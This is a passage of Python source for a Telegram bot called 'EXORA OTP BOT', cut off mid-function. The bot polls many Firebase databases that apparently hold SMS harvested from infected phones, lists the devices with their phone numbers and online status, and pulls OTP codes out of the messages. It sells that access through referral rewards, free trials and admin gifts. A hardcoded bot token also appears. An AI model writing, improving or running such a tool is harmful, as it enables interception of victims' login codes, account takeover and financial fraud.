
#!/usr/bin/env python3
"""
EXORA OTP BOT
- Multi-Firebase (40)
- Force Join + Captcha Verification
- Referral System
- 15 Minutes New User Free Trial
- Admin unlimited access
- SMS monitor auto-stop on access revoke
- SMS monitor idle timeout (10 min no button tap)
- Admin Gift Access (single user / all users)
"""

import os
import re
import json
import time
import asyncio
import logging
import gc
import random
from html import escape as html_escape
from collections import Counter
from datetime import datetime
from typing import Optional, Dict, List, Tuple, Set

import aiohttp
from telegram import (
    Bot,
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
)
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

# ============================================================
# CONFIG
# ============================================================
BOT_TOKEN = os.getenv(
    "BOT_TOKEN",
    "9005541318:AAEHHRTqjMs2cLwyp5m7cY1y8nhRQCMlj68",
).strip()
ADMIN_IDS = [
    int(x)
    for x in os.getenv("ADMIN_IDS", "8609011345,9101791807").split(",")
    if x.strip()
]

BRAND_NAME = "EXORA OTP BOT"

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
logger = logging.getLogger("FirebaseSMSBot")

# ============================================================
# CONSTANTS
# ============================================================
FB_REQUEST_TIMEOUT = 10
FB_RETRY_MAX = 1
FB_RETRY_BACKOFF = 1.2
FB_CLIENTS_MAX_BYTES = 50 * 1024 * 1024
FB_MESSAGES_LIMIT = 5
MAX_FIREBASES = 40
CLEANUP_INTERVAL = 60
SMS_MONITOR_INTERVAL = 1
SMS_MONITOR_DURATION = 300
SMS_MONITOR_IDLE_TIMEOUT = 600  # 10 minutes no button tap → auto stop
ADMIN_PANEL_EDIT_INTERVAL = 5

# New user free trial
NEW_USER_TRIAL_MINUTES = 15
NEW_USER_TRIAL_SECONDS = NEW_USER_TRIAL_MINUTES * 60

# Referral (existing calculation preserved)
REFERRAL_HOURS = 1
REFERRAL_SECONDS = REFERRAL_HOURS * 60

# Gift
GIFT_ACCESS_MAX_HOURS = 24 * 365  # 1 year max per gift

# Files
FORCE_JOIN_FILE = os.getenv("FORCE_JOIN_FILE", "force_join_channels.json")
USER_IDS_FILE = os.getenv("USER_IDS_FILE", "bot_users.json")
MAINTENANCE_FILE = os.getenv("MAINTENANCE_FILE", "maintenance_mode.json")
GLOBAL_FB_FILE = os.getenv("GLOBAL_FB_FILE", "global_firebases.json")
GLOBAL_DEVICE_CACHE_FILE = os.getenv(
    "GLOBAL_DEVICE_CACHE_FILE", "global_devices_cache.json"
)
CAPTCHA_STATE_FILE = os.getenv("CAPTCHA_STATE_FILE", "captcha_state.json")
REFERRAL_DB_FILE = os.getenv("REFERRAL_DB_FILE", "referrals.json")

ACCESS_CHECK_INTERVAL = 30
ADMIN_DEVICE_REFRESH_INTERVAL = 180

DEFAULT_CHANNELS = [
    {
        "id": "@EXORxPANEL",
        "label": "@EXORxPANEL",
        "url": "https://t.me/EXOR_PANEL",
    },
]


# ============================================================
# FILE HELPERS
# ============================================================
def _parse_channel_items(raw: str):
    channels = []
    for item in raw.split(","):
        item = item.strip()
        if not item:
            continue
        parts = [part.strip() for part in item.split("|", 2)]
        identifier = parts[0]
        label = parts[1] if len(parts) > 1 and parts[1] else identifier
        join_url = (
            parts[2]
            if len(parts) > 2 and parts[2]
            else (
                f"https://t.me/{identifier.lstrip('@')}"
                if identifier.startswith("@")
                else ""
            )
        )
        channels.append({"id": identifier, "label": label, "url": join_url})
    return channels


def _load_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, list):
            return [
                item
                for item in saved
                if isinstance(item, dict) and item.get("id")
            ]
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        pass
    return list(DEFAULT_CHANNELS)


def _save_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "w", encoding="utf-8") as fh:
            json.dump(REQUIRED_CHANNELS, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save force-join channels: %s", exc)


def _load_user_ids():
    try:
        with open(USER_IDS_FILE, "r", encoding="utf-8") as fh:
            values = json.load(fh)
        return {int(value) for value in values}
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError, ValueError):
        return set()


def _save_user_ids():
    try:
        with open(USER_IDS_FILE, "w", encoding="utf-8") as fh:
            json.dump(sorted(known_users), fh)
    except OSError as exc:
        logger.warning("could not save user ids: %s", exc)


def _load_maintenance_mode() -> bool:
    try:
        with open(MAINTENANCE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return (
            bool(saved.get("enabled", False))
            if isinstance(saved, dict)
            else bool(saved)
        )
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return False


def _save_maintenance_mode():
    try:
        with open(MAINTENANCE_FILE, "w", encoding="utf-8") as fh:
            json.dump({"enabled": maintenance_mode}, fh)
    except OSError as exc:
        logger.warning("could not save maintenance mode: %s", exc)


def _load_captcha_enabled() -> bool:
    try:
        with open(CAPTCHA_STATE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return (
            bool(saved.get("enabled", True))
            if isinstance(saved, dict)
            else True
        )
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return True


def _save_captcha_enabled():
    try:
        with open(CAPTCHA_STATE_FILE, "w", encoding="utf-8") as fh:
            json.dump({"enabled": captcha_enabled}, fh)
    except OSError as exc:
        logger.warning("could not save captcha state: %s", exc)


def _load_global_firebases():
    try:
        with open(GLOBAL_FB_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, list):
            return []
        out = []
        for i, item in enumerate(saved):
            if isinstance(item, dict) and item.get("url"):
                u = str(item["url"]).strip().rstrip("/")
                while u.endswith(".json"):
                    u = u[:-5].rstrip("/")
                if "firebaseio.com" in u or "firebasedatabase.app" in u:
                    tag = str(item.get("tag") or f"FB{i + 1}")
                    out.append((u, tag))
        return out
    except Exception:
        return []


def _save_global_firebases():
    try:
        payload = [{"url": url, "tag": tag} for url, tag in global_fb_list]
        with open(GLOBAL_FB_FILE, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save global firebases: %s", exc)


def _retag_global_firebases():
    global global_fb_list
    global_fb_list = [
        (url, f"FB{i + 1}") for i, (url, _) in enumerate(global_fb_list)
    ]


# ============================================================
# GLOBAL STATE
# ============================================================
REQUIRED_CHANNELS = _load_required_channels()
maintenance_mode = _load_maintenance_mode()
captcha_enabled = _load_captcha_enabled()
global_fb_list = _load_global_firebases()
_last_refresh_time: float = time.monotonic()

known_users = _load_user_ids()
user_access_state: Dict[int, bool] = {}
verified_access_users: Set[int] = set()

_referral_lock = asyncio.Lock()


def _load_referral_db() -> Dict[str, dict]:
    try:
        with open(REFERRAL_DB_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_referral_db():
    try:
        with open(REFERRAL_DB_FILE, "w", encoding="utf-8") as fh:
            json.dump(REFERRAL_DB, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save referral db: %s", exc)


REFERRAL_DB: Dict[str, dict] = _load_referral_db()

_PHONE_PATTERNS = [
    re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b"),
    re.compile(r"\b(?:phone|mobile|number)[\s:]*([6-9]\d{9})\b", re.IGNORECASE),
    re.compile(r"[^0-9]([6-9]\d{9})[^0-9]"),
    re.compile(r"(\+91[-\s]?[6-9][0-9]{9})"),
    re.compile(r"(?:\b91)([6-9][0-9]{9})\b"),
    re.compile(r"(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)"),
]
_PHONE_RE_ANY = re.compile(r"(?:\+?91[-\s]?|0)?([6-9]\d{9})")


# ============================================================
# REFERRAL HELPERS
# ============================================================
def _ensure_user_record(user_id: int) -> dict:
    uid = str(user_id)
    if uid not in REFERRAL_DB:
        REFERRAL_DB[uid] = {
            "access_expires_at": 0.0,
            "referrals": [],
            "referred_by": None,
            "referral_count": 0,
            "expired_notified": False,
            "cooldown_until": 0.0,
            "captcha_verified": False,
            "new_trial_used": False,
        }
    else:
        rec = REFERRAL_DB[uid]
        rec.setdefault("access_expires_at", 0.0)
        rec.setdefault("referrals", [])
        rec.setdefault("referred_by", None)
        rec.setdefault("referral_count", len(rec.get("referrals", [])))
        rec.setdefault("expired_notified", False)
        rec.setdefault("cooldown_until", 0.0)
        rec.setdefault("captcha_verified", False)
        rec.setdefault("new_trial_used", False)
    return REFERRAL_DB[uid]


def get_remaining_seconds(user_id: int) -> float:
    if user_id in ADMIN_IDS:
        return float("inf")
    rec = _ensure_user_record(user_id)
    return max(0.0, rec.get("access_expires_at", 0.0) - time.time())


def has_access(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    return get_remaining_seconds(user_id) > 0


def format_duration_seconds(seconds: int) -> str:
    try:
        seconds = int(seconds)
    except (TypeError, ValueError):
        seconds = 0
    if seconds <= 0:
        return "0m"
    total_minutes = seconds // 60
    hours = total_minutes // 60
    minutes = total_minutes % 60
    if hours > 0 and minutes > 0:
        return f"{hours}h {minutes}m"
    if hours > 0:
        return f"{hours}h"
    if minutes > 0:
        return f"{minutes}m"
    return f"{seconds}s"


def format_remaining_time(user_id: int) -> str:
    if user_id in ADMIN_IDS:
        return "Permanent ♾️"
    remaining = get_remaining_seconds(user_id)
    if remaining <= 0:
        return "Expired"
    return format_duration_seconds(int(remaining))


def grant_access(user_id: int, seconds: int):
    rec = _ensure_user_record(user_id)
    now = time.time()
    current = rec.get("access_expires_at", 0.0)
    if current < now:
        rec["access_expires_at"] = now + seconds
    else:
        rec["access_expires_at"] = current + seconds
    rec["expired_notified"] = False
    _save_referral_db()


def revoke_access(user_id: int):
    rec = _ensure_user_record(user_id)
    rec["access_expires_at"] = 0.0
    rec["expired_notified"] = False
    _save_referral_db()


def claim_new_user_trial(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return False
    rec = _ensure_user_record(user_id)
    if rec.get("new_trial_used"):
        return False
    rec["new_trial_used"] = True
    grant_access(user_id, NEW_USER_TRIAL_SECONDS)
    return True


async def process_referral(referrer_id: int, referred_id: int) -> dict:
    async with _referral_lock:
        if referrer_id == referred_id:
            return {"success": False, "reason": "self_referral"}
        if referrer_id in ADMIN_IDS:
            return {"success": False, "reason": "admin_referrer"}
        if str(referrer_id) not in REFERRAL_DB:
            return {"success": False, "reason": "invalid_referrer"}
        ref_rec = _ensure_user_record(referrer_id)
        new_rec = _ensure_user_record(referred_id)
        if new_rec.get("referred_by") is not None:
            return {"success": False, "reason": "already_referred"}
        if referred_id in ref_rec.get("referrals", []):
            return {"success": False, "reason": "duplicate"}
        now = time.time()
        current_expiry = ref_rec.get("access_expires_at", 0.0)
        if current_expiry < now:
            ref_rec["access_expires_at"] = now + REFERRAL_SECONDS
        else:
            ref_rec["access_expires_at"] = current_expiry + REFERRAL_SECONDS
        ref_rec["expired_notified"] = False
        ref_rec.setdefault("referrals", []).append(referred_id)
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        new_rec["referred_by"] = referrer_id
        _save_referral_db()
        return {
            "success": True,
            "reason": "ok",
            "referrer_remaining": format_remaining_time(referrer_id),
        }


async def check_referred_user_left(referred_id: int):
    try:
        uid = str(referred_id)
        if uid not in REFERRAL_DB:
            return None
        rec = REFERRAL_DB[uid]
        referrer_id = rec.get("referred_by")
        if not referrer_id:
            return None
        referrer_uid = str(referrer_id)
        if referrer_uid not in REFERRAL_DB:
            return None
        ref_rec = REFERRAL_DB[referrer_uid]
        if referred_id not in ref_rec.get("referrals", []):
            return None
        ref_rec["referrals"] = [
            r for r in ref_rec.get("referrals", []) if r != referred_id
        ]
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        revoke_access(referrer_id)
        rec["referred_by"] = None
        _save_referral_db()
        logger.info(
            "[REFERRAL] User %s left channel → referrer %s access revoked",
            referred_id,
            referrer_id,
        )
        return referrer_id
    except Exception as exc:
        logger.error("[REFERRAL] check_referred_user_left error: %s", exc)
        return None


# ============================================================
# PHONE EXTRACTION (DEEP SEARCH — FIX FOR FB1 18 ONLINE)
# ============================================================
def _extract_phone_str(val) -> str:
    if val is None:
        return ""
    if isinstance(val, bool):
        return ""
    if isinstance(val, (int, float)):
        s = str(int(val))
    else:
        s = str(val).strip()
    if not s:
        return ""
    m = _PHONE_RE_ANY.search(s)
    if m:
        return m.group(1)
    digits = re.sub(r"\D", "", s)
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    if len(digits) == 12 and digits.startswith("91") and digits[2] in "6789":
        return digits[2:]
    if len(digits) == 11 and digits.startswith("0") and digits[1] in "6789":
        return digits[1:]
    return ""


_PHONE_KEYS = (
    "mobno", "mob_no", "mob", "mobile", "mobileno", "mobile_no",
    "phone", "phoneno", "phone_no", "phone_number", "phonenumber",
    "number", "simno", "sim_no", "sim_number", "sim",
    "msisdn", "tel", "telephone", "contact", "sender", "address",
    "receiver", "receiver_number", "device_number",
)


def _find_phone_deep(obj) -> str:
    if obj is None:
        return ""
    if isinstance(obj, (str, int, float)) and not isinstance(obj, bool):
        return _extract_phone_str(obj)
    if isinstance(obj, dict):
        # Priority: known phone keys first
        for k, v in obj.items():
            if str(k).strip().lower() in _PHONE_KEYS:
                p = _extract_phone_str(v)
                if p:
                    return p
        # Then recursive nested search
        for v in obj.values():
            p = _find_phone_deep(v)
            if p:
                return p
        return ""
    if isinstance(obj, (list, tuple)):
        for item in obj:
            p = _find_phone_deep(item)
            if p:
                return p
        return ""
    return ""


# ============================================================
# FIREBASE HELPERS (ORIGINAL — UNTOUCHED)
# ============================================================
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str):
            return None
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None


def _load_global_device_cache():
    try:
        with open(GLOBAL_DEVICE_CACHE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, dict) or not isinstance(saved.get("devices"), dict):
            return {
                "devices": {},
                "online_count": 0,
                "offline_count": 0,
                "per_fb": {},
                "updated_at": "",
            }
        if "per_fb" not in saved:
            saved["per_fb"] = {}
        return saved
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return {
            "devices": {},
            "online_count": 0,
            "offline_count": 0,
            "per_fb": {},
            "updated_at": "",
        }


def _save_global_device_cache(cache):
    try:
        tmp = f"{GLOBAL_DEVICE_CACHE_FILE}.tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(cache, fh, ensure_ascii=False)
        os.replace(tmp, GLOBAL_DEVICE_CACHE_FILE)
    except OSError as exc:
        logger.warning("could not save device cache: %s", exc)


global_device_cache = _load_global_device_cache()


def fb_host_short(url: str) -> str:
    try:
        s = url.replace("https://", "").replace("http://", "")
        s = s.replace(".firebaseio.com", "").replace(".firebasedatabase.app", "")
        return s.split(".")[0][:30]
    except Exception:
        return url[:30]


def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    base = base_url.rstrip("/")
    p = (path or "").strip("/")
    q = (query or "").strip().lstrip("?")
    url = f"{base}/{p}/.json" if p else f"{base}/.json"
    if q:
        url += f"?{q}"
    return url


async def fb_get_json(
    session,
    url,
    *,
    timeout=FB_REQUEST_TIMEOUT,
    max_bytes=FB_CLIENTS_MAX_BYTES,
    retries=FB_RETRY_MAX,
):
    last_err = ""
    for attempt in range(retries + 1):
        try:
            async with session.get(
                url, timeout=aiohttp.ClientTimeout(total=timeout)
            ) as resp:
                status = resp.status
                if status == 413:
                    return None, "TOO_LARGE", "HTTP 413"
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, "TOO_LARGE", f"CL {cl}"
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, "TOO_LARGE", "too big"
                text = body.decode("utf-8", errors="ignore").strip()
                if status in (401, 403):
                    return None, "ACCESS_DENIED", f"HTTP {status}"
                if status == 404:
                    return None, "NOT_FOUND", "HTTP 404"
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF**attempt)
                        continue
                    return None, "TIMEOUT", last_err
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF**attempt)
                        continue
                    return None, "HTTP_ERROR", last_err
                if status >= 400:
                    return None, "HTTP_ERROR", f"HTTP {status}"
                if not text or text == "null":
                    return None, "EMPTY_DATA", "null/empty"
                try:
                    data = json.loads(text)
                except json.JSONDecodeError:
                    return None, "INVALID_JSON", "json decode"
                if data is None:
                    return None, "EMPTY_DATA", "null"
                return data, "SUCCESS", ""
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF**attempt)
                continue
            return None, "TIMEOUT", last_err
        except aiohttp.ClientError as e:
            last_err = f"{type(e).__name__}"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF**attempt)
                continue
            return None, "CONNECTION_ERROR", last_err
        except Exception as e:
            return None, "OTHER_ERROR", str(e)[:80]
    return None, "OTHER_ERROR", last_err or "retries exhausted"


def _get_device_name(info, cid):
    if not isinstance(info, dict):
        return cid
    for key in ("modelName", "model", "deviceName", "name"):
        v = info.get(key)
        if v and str(v).strip() and str(v) != "-":
            return str(v).strip()
    return cid


def _get_mob_no(info):
    if not isinstance(info, dict):
        return ""
    return _find_phone_deep(info)


def _newest_messages(msgs, limit=FB_MESSAGES_LIMIT):
    if not isinstance(msgs, dict):
        return []
    try:
        keys = sorted(msgs.keys(), key=lambda x: int(x), reverse=True)
    except (TypeError, ValueError):
        keys = list(msgs.keys())[::-1]
    return [msgs[k] for k in keys[:limit] if isinstance(msgs.get(k), dict)]


def _newest_with_keys(msgs, limit=FB_MESSAGES_LIMIT):
    if isinstance(msgs, list):
        out = []
        for i, value in list(enumerate(msgs))[-limit:][::-1]:
            if isinstance(value, dict):
                out.append((str(i), value))
        return out
    if not isinstance(msgs, dict):
        return []

    def _sort_token(k):
        s = str(k)
        try:
            return (0, int(s), "")
        except (TypeError, ValueError):
            return (1, 0, s)

    keys = sorted(msgs.keys(), key=_sort_token, reverse=True)
    out = []
    for k in keys[:limit]:
        v = msgs.get(k)
        if isinstance(v, dict):
            out.append((str(k), v))
    return out


def _extract_msg_body(m: dict) -> str:
    if not isinstance(m, dict):
        return ""
    for key in (
        "body",
        "message",
        "msg",
        "text",
        "content",
        "sms",
        "smsBody",
        "messageBody",
        "SMS",
        "msgBody",
    ):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return ""


def _extract_msg_sender(m: dict) -> str:
    if not isinstance(m, dict):
        return "Unknown"
    for key in (
        "sender",
        "from",
        "address",
        "number",
        "phone",
        "phoneNumber",
        "mobile",
        "mobNo",
        "src",
        "originator",
        "senderNumber",
        "fromNumber",
    ):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return "Unknown"


def _extract_msg_time(m: dict, fallback_key: str = "") -> str:
    if isinstance(m, dict):
        for key in (
            "time",
            "timestamp",
            "date",
            "receivedTime",
            "received_at",
            "sentTime",
            "dateTime",
            "createdAt",
        ):
            v = m.get(key)
            if v is not None and str(v).strip():
                return _format_time(v)
    if fallback_key:
        return _format_time(fallback_key)
    return "Unknown"


def _extract_otp(body: str) -> Optional[str]:
    if not body:
        return None
    text = str(body).replace("\u200b", " ").replace("\u00a0", " ")

    patterns = [
        r"\b(?:OTP|code|verification|verify|login|passcode)\D{0,20}(\d{4,8})\b",
        r"\b(\d{4,8})\b(?:\D{0,20})(?:OTP|code|verification|verify|login)\b",
    ]

    for pattern in patterns:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            try:
                candidate = match.group(1)
                if candidate and candidate.isdigit() and 4 <= len(candidate) <= 8:
                    return candidate
            except Exception:
                pass

    return None


def _otp_short_message(sender: str, body: str) -> str:
    parts = [part for part in re.split(r"[-_\s]+", str(sender)) if part]
    brand = "SMS"
    for part in parts:
        p = part.strip()
        if len(p) >= 3 and p.upper() not in ("S", "VM", "MSG", "SMS"):
            brand = p
            break
    return f"{brand.title()} login code received."


def _extract_number(sender: str) -> str:
    if not sender:
        return ""
    digits = re.sub(r"\D", "", sender)
    if len(digits) >= 10:
        return digits[-10:]
    return ""


def extract_phone_from_messages(msgs) -> Optional[str]:
    try:
        if not isinstance(msgs, dict):
            return None
        counts = Counter()
        for m in _newest_messages(msgs, limit=15):
            if not isinstance(m, dict):
                continue
            # 1) Deep search full message dict (sender/address/receiver/number/body etc.)
            deep_p = _find_phone_deep(m)
            if deep_p:
                counts[deep_p] += 1
            # 2) Original body pattern search
            text = _extract_msg_body(m)
            for pat in _PHONE_PATTERNS:
                for num in pat.findall(text):
                    d = re.sub(r"\D", "", num)
                    if len(d) == 10 and d[0] in "6789":
                        counts[d] += 1
                    elif len(d) == 12 and d.startswith("91") and d[2] in "6789":
                        counts[d[2:]] += 1
        return counts.most_common(1)[0][0] if counts else None
    except Exception:
        return None


# ============================================================
# FIREBASE FETCH (ORIGINAL — UNTOUCHED + MERGE SAFE)
# ============================================================
async def _try_fetch_clients(session, fb_url: str):
    data, status, _ = await fb_get_json(session, build_fb_endpoint(fb_url, ""))
    if status == "SUCCESS" and isinstance(data, dict):
        clients = None
        devices_node = data.get("devices") if isinstance(data.get("devices"), dict) else None
        if isinstance(data.get("clients"), dict):
            clients = data["clients"]
        elif devices_node:
            clients = devices_node
        messages = (
            data.get("messages") if isinstance(data.get("messages"), dict) else {}
        )
        if isinstance(clients, dict) and clients:
            # Merge missing phone/info fields from devices_node if both exist
            if isinstance(devices_node, dict) and devices_node and clients is not devices_node:
                for cid, dinfo in devices_node.items():
                    if cid in clients and isinstance(clients[cid], dict) and isinstance(dinfo, dict):
                        for k, v in dinfo.items():
                            clients[cid].setdefault(k, v)
            return clients, messages
    (cdata, cst, _), (ddata, dst, _) = await asyncio.gather(
        fb_get_json(
            session,
            build_fb_endpoint(fb_url, "clients"),
            max_bytes=FB_CLIENTS_MAX_BYTES,
            retries=0,
        ),
        fb_get_json(
            session,
            build_fb_endpoint(fb_url, "devices"),
            max_bytes=FB_CLIENTS_MAX_BYTES,
            retries=0,
        ),
    )
    cdict = cdata if (cst == "SUCCESS" and isinstance(cdata, dict) and cdata) else {}
    ddict = ddata if (dst == "SUCCESS" and isinstance(ddata, dict) and ddata) else {}
    if cdict and ddict:
        for cid, dinfo in ddict.items():
            if cid in cdict and isinstance(cdict[cid], dict) and isinstance(dinfo, dict):
                for k, v in dinfo.items():
                    cdict[cid].setdefault(k, v)
        return cdict, {}
    if cdict:
        return cdict, {}
    if ddict:
        return ddict, {}
    return {}, {}


async def _fetch_phone_lookup(session, fb_url: str, cid: str):
    try:
        murl = build_fb_endpoint(
            fb_url, f"messages/{cid}", query='orderBy="$key"&limitToLast=15'
        )
        fetched, status, _ = await fb_get_json(
            session,
            murl,
            max_bytes=FB_CLIENTS_MAX_BYTES,
            timeout=min(FB_REQUEST_TIMEOUT, 4),
            retries=0,
        )
        if status == "SUCCESS" and isinstance(fetched, dict):
            return cid, extract_phone_from_messages(fetched)
    except Exception:
        pass
    return cid, None


async def fetch_devices_from_one(
    fb_url: str,
    fb_tag: str,
    only_online: bool = True,
    prefetched=None,
) -> Dict[str, dict]:
    session = aiohttp.ClientSession(
        timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT)
    )
    result = {}
    try:
        clients, messages_node = (
            prefetched or await _try_fetch_clients(session, fb_url)
        )
        if not clients:
            return {}
        phone_lookups = {}
        lookup_ids = [
            str(cid)
            for cid, info in clients.items()
            if isinstance(info, dict)
            and (not only_online or info.get("status") is True)
            and not _get_mob_no(info)
            and not isinstance(messages_node.get(cid), dict)
        ][:50]
        if lookup_ids:
            lookup_results = await asyncio.gather(
                *[_fetch_phone_lookup(session, fb_url, cid) for cid in lookup_ids],
                return_exceptions=True,
            )
            phone_lookups = {
                cid: phone
                for result in lookup_results
                if isinstance(result, tuple)
                for cid, phone in [result]
                if phone
            }
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = info.get("status") is True
                if only_online and not is_online:
                    continue
                if not only_online and is_online:
                    continue
                phone = _get_mob_no(info)
                if not phone:
                    m_data = (
                        messages_node.get(cid)
                        if isinstance(messages_node, dict)
                        else None
                    )
                    if not isinstance(m_data, dict):
                        try:
                            ext = phone_lookups.get(str(cid))
                            if ext:
                                phone = ext
                        except Exception:
                            pass
                    if isinstance(m_data, dict) and m_data:
                        ext = extract_phone_from_messages(m_data)
                        if ext:
                            phone = ext
                if not phone:
                    continue
                prefixed_id = f"{fb_tag}|{cid}"
                result[prefixed_id] = {
                    "name": _get_device_name(info, cid),
                    "phone": phone,
                    "raw": info,
                    "online": is_online,
                    "fb_url": fb_url,
                    "fb_tag": fb_tag,
                    "real_cid": cid,
                }
            except Exception:
                continue
        return result
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_from_one(
    fb_url: str, fb_tag: str, prefetched=None
) -> Tuple[int, int]:
    session = aiohttp.ClientSession(
        timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT)
    )
    online = 0
    offline = 0
    try:
        clients, _ = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return 0, 0
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = info.get("status") is True
                if is_online:
                    online += 1
                else:
                    offline += 1
            except Exception:
                continue
        return online, offline
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_all_firebases(
    fb_list: List[tuple], prefetched=None
) -> Tuple[int, int, Dict[str, dict]]:
    prefetched = prefetched or {}
    tasks = [
        fetch_counts_from_one(url, tag, prefetched=prefetched.get(url))
        for url, tag in fb_list
    ]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    total_online = 0
    total_offline = 0
    per_fb: Dict[str, dict] = {}
    for (url, tag), r in zip(fb_list, results):
        if isinstance(r, Exception) or not r:
            per_fb[tag] = {"online": 0, "offline": 0}
            continue
        per_fb[tag] = {"online": r[0], "offline": r[1]}
        total_online += r[0]
        total_offline += r[1]
    return total_online, total_offline, per_fb


async def fetch_devices_all_firebases(
    fb_list: List[tuple],
    only_online: bool = True,
    max_per_fb: int = 100,
    prefetched=None,
) -> Dict[str, dict]:
    prefetched = prefetched or {}
    tasks = [
        fetch_devices_from_one(
            url, tag, only_online, prefetched=prefetched.get(url)
        )
        for url, tag in fb_list
    ]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    merged = {}
    for r in results:
        if isinstance(r, Exception) or not r:
            continue
        for k, v in list(r.items())[:max_per_fb]:
            merged[k] = v
    return merged


async def refresh_global_device_cache():
    global global_device_cache, _last_refresh_time
    if not global_fb_list:
        global_device_cache = {
            "devices": {},
            "online_count": 0,
            "offline_count": 0,
            "per_fb": {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
        return global_device_cache
    try:
        devices_task = fetch_devices_all_firebases(
            global_fb_list, only_online=True, max_per_fb=150
        )
        counts_task = fetch_counts_all_firebases(global_fb_list)
        devices, (online_count, offline_count, per_fb) = await asyncio.gather(
            devices_task, counts_task
        )
        global_device_cache = {
            "devices": devices or {},
            "online_count": len(devices or {}),
            "raw_online_count": online_count,
            "offline_count": offline_count,
            "per_fb": per_fb or {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
    except Exception as exc:
        logger.error("global device cache refresh failed: %s", exc)
    return global_device_cache


async def _global_device_refresh_loop():
    global _last_refresh_time
    while True:
        try:
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("global device refresh loop: %s", exc)
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)


async def fetch_last_sms(
    fb_url: str, device_id: str, limit: int = FB_MESSAGES_LIMIT
):
    session = aiohttp.ClientSession(
        timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT)
    )
    try:
        url = build_fb_endpoint(
            fb_url,
            f"messages/{device_id}",
            query=f'orderBy="$key"&limitToLast={limit}',
        )
        data, status, _ = await fb_get_json(session, url)
        if status == "SUCCESS" and isinstance(data, (dict, list)):
            return _newest_with_keys(data, limit=limit)
        url = build_fb_endpoint(fb_url, f"messages/{device_id}")
        data, status, _ = await fb_get_json(session, url)
        if status != "SUCCESS" or not isinstance(data, (dict, list)):
            return []
        return _newest_with_keys(data, limit=limit)
    finally:
        try:
            await session.close()
        except Exception:
            pass


# ============================================================
# SESSION STORE
# ============================================================
user_sessions: Dict[int, dict] = {}
sms_monitor_tasks: Dict[int, asyncio.Task] = {}
sms_monitor_state: Dict[int, dict] = {}
admin_panel_live_tasks: Dict[int, asyncio.Task] = {}
bot_instance: Optional[Bot] = None
BOT_USERNAME: str = "Otp_random_bot"


# ============================================================
# FORCE JOIN HELPERS
# ============================================================
def _is_member_status(status: str) -> bool:
